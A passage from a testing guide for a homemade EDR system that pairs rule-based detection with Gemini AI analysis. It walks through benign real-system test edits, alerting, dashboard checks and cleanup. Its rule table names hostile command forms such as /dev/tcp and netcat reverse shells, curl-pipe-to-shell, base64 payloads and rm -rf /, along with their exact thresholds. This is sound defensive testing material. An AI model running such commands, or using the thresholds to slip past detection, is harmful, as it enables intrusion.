   reverse shell via /dev/tcp"`.
5. A real edit to a real critical system file - nothing else needed,
   the agent's native `inotify` watch (Part 0/Part 4) detects the
   modification itself within a couple of seconds and reports it
   automatically:
   ```bash
   sudo bash -c 'echo "# edr-defense-test $(date)" >> /etc/hosts'
   sleep 15
   curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=file_integrity&include_analysis=true&limit=1" | python3 -m json.tool
   curl -s "http://localhost:5000/api/alerts?limit=1" | python3 -m json.tool
   # revert the real edit immediately afterward:
   sudo sed -i '/edr-defense-test/d' /etc/hosts
   ```
   (The `sudo bash -c '...'` line above is itself also a real command,
   so it'll separately show up as a harmless `shell_command` event too
   - the `event_type=file_integrity` filter is what keeps this check
   looking at the right one.)
   **Pass:** `threat_level: "critical"`, summary mentions `"Modification
   detected on critical file: /etc/hosts"`, plus a new `Alert` row (if
   `ALERT_MIN_THREAT_LEVEL` is at or below `critical`, true by default).

---

### TC-6.8: LOW — 5 real test cases (AI-judgment dependent, honestly)

No rule in `app/rules/` ever outputs `threat_level: "low"` directly -
check the table in Part 0/Quick reference, the lowest any rule goes is
`"medium"`. `"low"` only ever appears when the Gemini AI *downgrades* a
rule's verdict after seeing the surrounding context (Part 7 covers this
mechanism in depth). That makes every case below a **real action that
commonly gets downgraded, not a guaranteed one** - present this
honestly in your defense as a deliberate design choice (the AI reduces
alert fatigue on real, low-risk activity that a rule alone can't tell
apart from something worse), not as a deterministic test. For the best
chance of a downgrade, run each one **by itself**, with nothing else
suspicious in the same 5-minute window - if you stack several of
TC-6.5/6.6's real actions close together instead, the AI may
*correctly* judge the pattern as more suspicious together, which is
correct correlation behavior, not a failure.

1. Re-run TC-6.5 item 3 (`chmod +x ../testcases/deploy.sh`) alone, with
   no other activity nearby.
2. Re-run TC-6.5 item 4 (`chmod +x ../testcases/healthcheck.sh`) alone.
3. Re-run TC-6.5 item 5 (`chmod +x ../testcases/backup.sh`) alone.
4. A real sudo typo immediately self-corrected - run this in a fresh
   5-minute window, separate from TC-6.2's sequence:
   ```bash
   sudo -k
   sudo whoami    # type a WRONG password
   sudo whoami    # now type the CORRECT password
   ```
   The single real failure is `"medium"` by rule; with no further
   failures and an immediate real success, the AI often judges this as
   routine human error rather than an attack.
5. Re-run TC-6.6 item 4 (the base64-decoded `echo demo-payload-executed`)
   alone, amid otherwise normal real activity - the AI can recognize
   the decoded content is harmless and no other suspicious activity is
   nearby.

For items 1-3 and 5, check (waiting `sleep 15` first, same reason as
every other suspicious-event check above):
```bash
sleep 15
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=shell_command&include_analysis=true&limit=1" | python3 -m json.tool
```
For item 4 (a real `auth`-type event, not `shell_command`), use
`event_type=auth` instead:
```bash
sleep 15
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&event_type=auth&include_analysis=true&limit=1" | python3 -m json.tool
```
**Pass (typical):** `threat_level: "low"`.
**Also correct:** the rule's `"medium"`/`"high"` floor, if the AI
(reasonably) doesn't downgrade that particular run.

---

<a id="part-7"></a>
## Part 7 — AI analysis deep dive

`app/services/analysis_service.py` only calls Gemini when the rule
engine already flagged the event as suspicious (`verdict["suspicious"]`)
- benign events never make an API call, which keeps cost and noise
down. When it does call out, it sends a **batch**: every event from
the same `agent_id` in the last 5 minutes (up to 10), not just the one
triggering event - giving the AI the surrounding context.

### TC-7.1: Confirm AI is actually being used, not just the rule fallback
```bash
curl -s "http://localhost:5000/api/events?agent_id=laptop-001&include_analysis=true&limit=1" | python3 -c "
import json,sys
a = json.load(sys.stdin)['events'][0]['analysis']
print('confidence_score:', a['confidence_score'])
print('recommended_action:', a['recommended_action'])
"
```
**Pass (AI-backed):** both non-null, `analysis_summary` reads like
natural language, not the rule's templated `"[rule_name] reason"`
string.
**Pass (rule fallback):** both `null`, summary matches the rule's
exact templated text - this is also correct, and happens when
`GEMINI_API_KEY` is empty, the API call fails, or the response
doesn't validate (see `app/ai/gemini_client.py`). The system is
designed to **fail safe to the rule verdict**, never to leave an event
unclassified.

### TC-7.2: Multi-event correlation
Trigger the sudo escalation from TC-6.2 right after an SSH brute force
(TC-6.3, or replay 5 `"Failed password..."` lines directly into
`/var/log/auth.log` via your own real failed attempts) within the same
5-minute window, then check the *last* event's analysis:
**Pass:** the AI's summary references **both** the earlier SSH
activity and the sudo attempts as one connected incident, with a
`recommended_action` addressing the whole chain - not just the single
triggering line. This is the batch context window working as
designed.

### TC-7.3: Deliberately test the fallback path
```bash
# in manager/.env, temporarily:
GEMINI_API_KEY=
```
Restart the manager, repeat TC-6.7 item 5 (the real `/etc/hosts` edit).
**Pass:** `threat_level:
"critical"` still comes through correctly, `confidence_score: null`,
summary is the rule's templated text - proving the system works
completely correctly even with zero AI involvement, just less richly.
Restore your real key afterward.

---

<a id="part-8"></a>
## Part 8 — Alerting deep dive

`ALERT_MIN_THREAT_LEVEL` (default `high`) gates which analyses produce
an `Alert` row at all - `low`/`medium`/`none` never alert regardless of
mode. `ALERT_MODE` only changes *how* a qualifying alert is delivered.

### TC-8.1: Below-threshold events never alert
Confirm a `medium` event (one failed sudo attempt, TC-6.2's first try)
produces **no** new row in `/api/alerts` - only the 3rd (escalated to
`high`) and critical events should.

### TC-8.2: Console mode (safe, repeatable)
With `ALERT_MODE=console`, trigger TC-6.7 item 5 (the real `/etc/hosts`
edit) and check the manager's terminal output - you'll see the full
email subject/body logged instead of sent. `Alert.status` is still
`"sent"` (console mode always "delivers" by logging - see
`app/alerts/email_sender.py`).

### TC-8.3: Real SMTP delivery (sends a real email - deliberate, not automatic)
```bash
# in manager/.env:
ALERT_MODE=smtp
```
Restart the manager, trigger TC-6.7 item 5 again, then check your
actual inbox. **Pass:** email arrives, `Alert.status: "sent"`,
`Alert.sent_at` populated with a real timestamp. If it fails, check
`SMTP_*` credentials and that you're using a Gmail **App Password**,
not your normal password; `Alert.status` would show `"failed"` and the
manager's terminal would log the SMTP error.

**Remember to decide what `ALERT_MODE` you actually want left running**
afterward - it's easy to leave it on `smtp` and forget, or vice versa.

---

<a id="part-9"></a>
## Part 9 — Dashboard walkthrough

Open `http://localhost:5000/dashboard`. After working through Parts
6-8, you should see:

- **Health pill** (top right): green, polling `/health` automatically.
- **Agents panel**: `laptop-001` listed online, with its real hostname
  and the real local IP the agent auto-detected via `getifaddrs()`.
- **Threat Level Distribution bar**: segments for `none` (benign +
  first sudo failures), `medium`, `high`, `critical` (brute force,
  escalations, file/command scenarios) - proportions should roughly
  match what you triggered.
- **Threat Feed / Recent Events**: every scenario from Part 6, newest
  first, each row expandable (click it) to show the full AI or
  rule-based analysis inline.
- **Recent Alerts**: one row per qualifying event from Part 8, with
  its target event's hostname/agent/threat level shown.
- Theme toggle (sun/moon icon): confirm both dark and light render
  correctly.

**Pass:** everything above renders with no console errors (open
browser dev tools, check the Console tab) and the data matches what
you generated, not stale/cached numbers - use the refresh button or
wait for auto-refresh.

---

<a id="part-10"></a>
## Part 10 — Automated regression suites

Run all three independently of everything above - they don't depend
on any state from Parts 1-9:

```bash
cd manager && pytest -q && cd ..
cd agent && make test && cd ..
python3 tests/integration/run_integration_tests.py
```
**Pass:** `103 passed` (manager - may grow as you add tests), 3x `all
tests passed` (agent), `12/12 scenarios passed.` (integration). The
integration script builds and runs its own throwaway agent + manager
on isolated ports/database, so it's safe to run any time, even while
your laptop-as-endpoint agent from Part 4 is still running.

---

<a id="part-11"></a>
## Part 11 — Going further (optional)

These extend realism beyond what this guide covers, if you want to
push further:

- **Run the agent as a systemd service** so it survives reboots/logouts:
  create `/etc/systemd/system/edr-agent.service` with
  `ExecStart=/path/to/agent/build/edr-agent /path/to/agent.conf`,
  `WorkingDirectory=` set to wherever your `shell_history`/
  `file_integrity` files live, then `sudo systemctl enable --now edr-agent`.
- **Real shell-command monitoring**: hook bash's `PROMPT_COMMAND` (or
  use `auditd`'s `execve` rules) to append every command you run into
  the `shell_history` file the agent already watches, instead of
  manually echoing test lines.
- **Real file-integrity monitoring**: install `auditd` with watch
  rules on `/etc/passwd`, `/etc/shadow`, etc. (`auditctl -w
  /etc/shadow -p wa`), and have a small wrapper script translate
  `ausearch`/`aureport` output into lines appended to the
  `file_integrity` file.
- **Multiple real endpoints**: run the agent on a second machine (a
  VM, a Raspberry Pi, a cloud box) with `manager_host` pointing at
  this laptop's LAN IP instead of `127.0.0.1`, and `TCP_HOST=0.0.0.0`
  already allows that - no manager code change needed.

None of these are required for "the system works" - they're how you'd
harden this from a test setup into something closer to continuous
real deployment.

---

<a id="part-12"></a>
## Part 12 — Cleanup

```bash
# Stop both processes (Ctrl+C in their terminals, or):
pkill -f "run.py"
pkill -f "edr-agent"

# IMPORTANT: do NOT revert the PROMPT_COMMAND="history -a" line in
# ~/.bashrc (Part 4) - that's a permanent, intentional configuration
# this EDR depends on for real-time shell-command capture, not test
# scaffolding to clean up.

# Stop any leftover demo servers/listeners from TC-6.7:
pkill -f "http.server 8099" 2>/dev/null
pkill -f "http.server 8098" 2>/dev/null
pkill -f "nc -l 4444" 2>/dev/null
rm -rf /tmp/edr_demo_http /tmp/edr_demo_nc.log

# Confirm /etc/hosts is back to normal (TC-6.7 item 5 reverts inline,
# but double-check no leftover "edr-defense-test" lines remain):
grep edr-defense-test /etc/hosts && sudo sed -i '/edr-defense-test/d' /etc/hosts

# Confirm the throwaway demo accounts from TC-6.6 are gone (they're
# deleted inline right after each test, but double-check):
id edr_demo_user1 2>/dev/null && sudo userdel -r edr_demo_user1
id edr_demo_user2 2>/dev/null && sudo deluser edr_demo_user2

# Remove this guide's local test artifacts (adjust path to wherever
# you launched the agent from):
rm -f shell_history file_integrity agent/config/agent.conf

# If you did TC-6.3, decide whether to keep sshd enabled or disable it:
sudo systemctl disable --now ssh

# Revert any temporary .env changes from Parts 7-8
# (GEMINI_API_KEY, ALERT_MODE) back to your real day-to-day values.
```

---

<a id="quick-reference"></a>
## Quick reference

### Rule thresholds (exact, from source)

| Rule | File | Trigger | Threat level |
|---|---|---|---|
| SSH brute force | `ssh_bruteforce.py` | 5+ `"failed password"`/`"authentication failure"` from one agent in 5 min | `high` |
| SSH compromise | `ssh_bruteforce.py` | `"accepted password"`/`"session opened for user"` within 5 min of 3+ failures | `critical` |
| Sudo failure (1st-2nd) | `sudo_failure.py` | `sudo...(incorrect password\|authentication failure\|not in the sudoers)` | `medium` |
| Sudo failure (3rd+) | `sudo_failure.py` | same pattern, 3+ in 5 min | `high` |
| Download-and-execute | `suspicious_command.py` | `(curl\|wget) ... \| (sh\|bash)` | `critical` |
| Reverse shell (netcat) | `suspicious_command.py` | `(nc\|ncat) ... -e /bin/(sh\|bash)` | `critical` |
| Reverse shell (`/dev/tcp`) | `suspicious_command.py` | `/dev/tcp/` | `critical` |
| Destructive delete | `suspicious_command.py` | `rm -rf /` | `critical` |
| Base64 payload | `suspicious_command.py` | `base64 -d ... \| (sh\|bash)` | `high` |
| Account creation | `suspicious_command.py` | `useradd`/`adduser` | `high` |
| Made executable | `suspicious_command.py` | `chmod +x` | `medium` |
| Critical file change | `critical_file_modification.py` | mentions `/etc/passwd`, `/etc/shadow`, `/etc/sudoers`, `/etc/ssh/sshd_config`, `/etc/crontab`, or `/etc/hosts` | `critical` |

### Default `log_source` -> `event_type` mapping

See the table in [Part 0](#part-0).

### Ports and paths

| What | Default |
|---|---|
| Manager HTTP/dashboard | `http://localhost:5000` |
| Manager TCP receiver | `127.0.0.1:9000` |
| Manager DB | `manager/instance/manager.db` |
| Agent config | `agent/config/agent.conf` |
| Agent binary | `agent/build/edr-agent` |

---

<a id="troubleshooting"></a>
## Troubleshooting

- **`log_watcher: cannot open /var/log/auth.log`** — your user isn't
  in the `adm` group (Part 1). `groups` to check, `sudo usermod -aG
  adm $(whoami)` then log out/in to fix.
- **Event arrives but `event_type: "generic"` and `threat_level`
  always `"none"`** — `log_source` doesn't exactly match one of the
  strings in Part 0's table. Check `parsed_message.log_source` in the
  API response character-for-character against your `agent.conf`'s
  `log_sources`.
- **`curl: (7) Failed to connect`** — manager isn't running, or
  something else already bound port 5000/9000
  (`ss -ltn | grep -E ':5000|:9000'`).
- **Agent prints `will retry connecting` forever** — manager isn't
  actually listening on the port/host the agent is configured for;
  double check `manager_host`/`manager_port` in `agent.conf` against
  `TCP_HOST`/`TCP_PORT` in `manager/.env`.
- **No alert row after a critical event** — check
  `ALERT_MIN_THREAT_LEVEL`; alerts only fire at or above that level.
- **Real SMTP test fails (`Alert.status: "failed"`)** — almost always
  a Gmail App Password issue: confirm 2-Step Verification is on and
  you generated an App Password specifically, not your account
  password.
- **`sudo -k; sudo whoami` doesn't actually prompt for a password** —
  some systems cache sudo credentials longer, or your terminal session
  already has NOPASSWD configured; check `sudo -l` for your effective
  sudo policy, or just try a different machine/session.
- **Two events with the same timestamp seem to show in the "wrong"
  order on the dashboard** — make sure you've pulled the fix described
  in TC-M8; this was a real bug found and fixed during Milestone 9
  (see `docs/defense-notes.md`).
- **Agent prints `agent: send failed, connection lost` and reconnects
  right when you trigger a suspicious/critical scenario, even though the
  event and alert actually went through** — this was a real bug: the
  manager only replies to the agent after fully processing the event
  (rule engine, then for suspicious events a Gemini AI call, then for
  alert-worthy events an SMTP send), which routinely takes 10+ seconds,
  but the agent's TCP socket (`agent/src/tcp_client.c`) used a hardcoded
  5-second receive timeout — shorter than the very path that matters
  most for alerting. Fixed by raising the timeout to 30s. If you still
  see this on a slow connection or a slow Gemini response, that's the
  symptom to look for; check the manager's terminal/log for
  `alerts_sent=1` on the same event to confirm the alert still fired
  server-side regardless of what the agent's socket reported.
